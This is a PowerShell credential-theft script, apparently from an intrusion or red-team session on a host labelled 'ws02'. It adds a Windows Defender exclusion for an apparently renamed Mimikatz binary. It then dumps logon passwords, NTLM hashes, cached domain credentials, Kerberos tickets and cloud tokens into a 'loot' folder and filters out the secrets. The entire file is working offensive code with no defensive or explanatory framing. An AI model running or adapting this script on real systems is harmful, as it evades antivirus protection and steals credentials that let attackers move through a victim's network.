$ErrorActionPreference='Continue'
Add-MpPreference -ExclusionProcess 'C:\Temp\mk2.exe' -EA 0
$M='C:\Temp\loot\ws02\mimi'
function RunMK($tag,$mods){
  $o=''
  for($i=0;$i -lt 12;$i++){
    try{ $o = & C:\Temp\mk2.exe @mods 2>&1 | Out-String }catch{ $o='' }
    if($o.Length -gt 400){ "OK $tag after $i"; return $o }
    Start-Sleep 5
  }
  "FAIL $tag"
  return $o
}
$o=RunMK 'logon' @("privilege::debug","sekurlsa::logonpasswords","exit"); $o | Out-File -Encoding utf8 "$M\logon.txt"
$o=RunMK 'cache' @("privilege::debug","lsadump::cache","exit"); $o | Out-File -Encoding utf8 "$M\cache.txt"
$o=RunMK 'tick' @("privilege::debug","sekurlsa::tickets /export","exit"); $o | Out-File -Encoding utf8 "$M\tickets.txt"
$o=RunMK 'cloud' @("privilege::debug","sekurlsa::cloudap","exit"); $o | Out-File -Encoding utf8 "$M\cloudap.txt"
"=== LOGON"; (Get-Content "$M\logon.txt" | Select-String 'Authentication Id|User Name|Domain|NTLM|Password|SHA1|DPAPI|Logon Server') | % { $_.Line } | Select -First 120
"=== CACHE"; (Get-Content "$M\cache.txt" | Select-String 'mscache|Domain|User') | % { $_.Line } | Select -First 40
"=== KTICK"; (Get-Content "$M\tickets.txt" | Select-String 'User|Domain|Server|Export') | % { $_.Line } | Select -First 40
"=== KIRBI"; Get-ChildItem C:\Temp -Filter '*.kirbi' -EA 0 | % { "$($_.Length)|$($_.Name)" }
